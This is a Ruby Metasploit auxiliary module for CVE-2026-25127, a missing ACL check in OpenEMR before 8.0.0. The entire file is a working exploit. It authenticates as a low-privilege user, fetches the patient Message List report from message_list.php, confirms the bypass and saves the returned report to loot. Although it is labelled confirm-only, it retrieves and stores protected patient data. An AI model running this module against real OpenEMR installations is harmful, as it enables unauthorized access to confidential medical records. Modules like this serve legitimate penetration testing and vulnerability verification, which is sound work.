##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Broken Access Control',
        'Description' => %q{
          interface/reports/message_list.php in OpenEMR prior to 8.0.0 lacked a
          server-side ACL check, so a low-privilege user without the
          patients/med ACL could view the patient Message List report by direct
          request. Patch ad902d6 (8.0.0) adds
          AclMain::aclCheckCore('patients','med').

          This is a confirm-only module: it authenticates as a low-privilege
          Front Office user and demonstrates that the Message List report is
          returned instead of an authorization denial, proving the missing
          patients/med ACL check (CWE-284).
        },
        'Author' => [
          'Rezwanul Haque', # CVE research / PoC synthesis
          'AMENDER'         # module synthesis
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25127']
        ],
        'DisclosureDate' => '2026-02-20',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Low-privilege OpenEMR username', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'Password for the OpenEMR user', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  # Markers that indicate failure / denial / lost session rather than real evidence.
  FAIL_MARKERS = [
    'Not authorized',
    'Access denied',
    'login_screen.php',
    'unauthorized',
    'Site ID is missing',
    'session timeout',
    'timed out'
  ].freeze

  def site
    datastore['SITE']
  end

  # Returns the Set-Cookie values from a response, or the current cookies if none.
  def refresh_cookies(res, current)
    return current if res.nil?

    fresh = res.get_cookies
    return current if fresh.nil? || fresh.strip.empty?

    fresh
  end

  # Step 1: seed the PHP session.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )
    return nil unless res

    res.get_cookies
  end

  # Step 2: POST the login and finalize the two-phase (token_main) session.
  def login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => site,
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    return nil unless res

    # Transport-level sanity: anything other than a normal page/redirect is a hard failure.
    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP #{res.code} during login")
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/i || location =~ /error=1/i ||
       body =~ /login_screen\.php/i || body =~ /error=1/i
      print_error('Authentication failed (credentials rejected)')
      return nil
    end

    cookies = refresh_cookies(res, cookies)

    # Two-phase (OpenEMR 7.0.3+): must fetch main.php?token_main=... to authenticate the session.
    if location =~ /token_main/i
      fin = send_request_cgi(
        'method' => 'GET',
        'uri' => location.start_with?('http') ? location : normalize_uri(target_uri.path, location),
        'cookie' => cookies,
        'vars_get' => { 'site' => site }
      )
      cookies = refresh_cookies(fin, cookies)
    end

    cookies
  end

  def run
    print_status("Seeding session at #{peer}")
    cookies = seed_session
    if cookies.nil?
      print_error('Could not reach the OpenEMR login screen')
      return
    end

    print_status("Authenticating as low-privilege user '#{datastore['USERNAME']}'")
    cookies = login(cookies)
    return if cookies.nil?

    print_status('Requesting the Message List report (interface/reports/message_list.php)')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response from the Message List report endpoint')
      return
    end

    body = res.body.to_s

    # Any denial / lost-session marker means the ACL held (or the session dropped) -> not vulnerable here.
    hit = FAIL_MARKERS.find { |m| body =~ /#{Regexp.escape(m)}/i }
    if hit
      print_error("Request was denied or session invalid (matched: #{hit}) -- target not confirmed vulnerable")
      return
    end

    unless body =~ /Message List/i
      print_error("Response did not contain the expected 'Message List' report content -- not confirmed")
      return
    end

    print_good("Low-privilege user retrieved the Message List report without a patients/med ACL -- #{peer} is vulnerable to CVE-2026-25127")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message List Report Broken Access Control (CVE-2026-25127)',
      refs: references,
      info: "Low-privilege user '#{datastore['USERNAME']}' retrieved interface/reports/message_list.php"
    )

    path = store_loot(
      'openemr.message_list',
      'text/html',
      rhost,
      body,
      'message_list.html',
      'OpenEMR Message List report disclosed to low-privilege user'
    )
    print_status("Report body stored: #{path}")
  end
end
